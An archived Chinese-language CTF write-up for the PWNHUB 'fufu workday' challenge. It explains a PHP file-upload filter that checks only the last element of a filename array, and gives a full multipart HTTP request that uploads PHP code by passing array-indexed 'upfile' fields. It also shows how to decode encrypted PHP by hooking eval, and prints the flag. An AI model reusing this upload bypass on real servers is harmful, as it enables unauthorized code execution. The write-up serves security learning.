---
title: PWNHUB 公开赛 / 傻 fufu 的工作日 Writeup
author: Virink
blog_name: Index - Virink's Blog
blog_url: https://virink.github.io/
source_url: https://virink.github.io/2017/09/20/pwnhub_writeups_sha_fu_fu_workdays.html
published_at: '2017-09-20'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Virink
- 技术博客
- CTF
- Writeup
- 代码审计
- AUDIT
- php
- writeups
- pwnhub
summary: Virink的小站,记录杂文与分享一些技术文章
license: 版权归原作者所有
content_hash: sha256:83b256a07331edfe903817d1ba8120eae08d3b91ff2e0029d03a8d6b58b76ed1
---

> **原文标题**：PWNHUB 公开赛 / 傻 fufu 的工作日 Writeup
> **作者 / 博客**：Virink（[Index - Virink's Blog](https://virink.github.io/)）
> **原文链接**：<https://virink.github.io/2017/09/20/pwnhub_writeups_sha_fu_fu_workdays.html>
> **发布日期**：2017-09-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x01 题目介绍

啊～又到了（划水的）工作日，工作一整天，人都傻 fufu 的了…

不如让我们来跟胖哈勃来一场星际旅行吧！

旅行直通票就在下面这个地址里喔：
<http://54.223.120.147:8088/>

快来！就差你啦

## 0x02 Writeup

### 拿源码

忙里偷闲，随便看了下，没想到还有源码。。。

后来意外看到提示，原来这题目还有源码的啊

随手加个`.bak`就下了。

盲测的时候，其实就差最后一丢丢了。。

### 看源码

这个题目真心简单，没源码可以是个好题目，有源码就。。。。

根据`include 'UploadFile.class.php';`又下了个源码文件，

大概看一下就发现了漏洞,

```
if(!in_array($filename[count($filename)-1], $this->allow_ext)) {
```

另外，其实首页也有提示的**Allow One Image File**

说白了，这个也就是php数组的一个特性吧。(其它语言有没有我就不知道了)

加上这段代码就能够清晰看到具体问题了

```
// :81
print_r($filename);
print_r(count($filename)-1);
print_r("\n");
print_r("ext : ".($filename[count($filename)-1]));
```

### Playload

```
POST / HTTP/1.1
Host: 54.223.120.147:8088
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjkgFYqhd2mQQqbSq
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
DNT: 1
Referer: http://54.223.120.147:8088/
Accept-Language: en,zh-CN;q=0.8,zh;q=0.6,zh-TW;q=0.4
Connection: close

------WebKitFormBoundaryjkgFYqhd2mQQqbSq
Content-Disposition: form-data; name="upfile[1]"

gif
------WebKitFormBoundaryjkgFYqhd2mQQqbSq
Content-Disposition: form-data; name="upfile[]"

php
------WebKitFormBoundaryjkgFYqhd2mQQqbSq
Content-Disposition: form-data; name="upfile"; filename="deafult.jpg"
Content-Type: image/jpeg

<?php
show_flag();
?>
------WebKitFormBoundaryjkgFYqhd2mQQqbSq--
```

### 解密

新增提示 ： **说明：花钱解密源码和说不清源码解密方式的同学，酌情往后排，能说清楚源码解密原理并给出方法的同学加分。**

源码解密方式，23333

这个特简单，万能的XDebug就能过分分钟解决了，我的教程视频也讲过这个方法吧？（咦，我讲过吗？）

一般的加密基本上都会用到eval执行的

另一个方法就是弄个php的插件，Hook他的eval函数相关，直接输出~~

### Flag

pwnhub{flag:ec8ae6e67b7e4369e49075426e5e47ef}

### PHPjiami_decode

[phpext_phpjiami_decode](https://github.com/virink/phpext_phpjiami_decode)
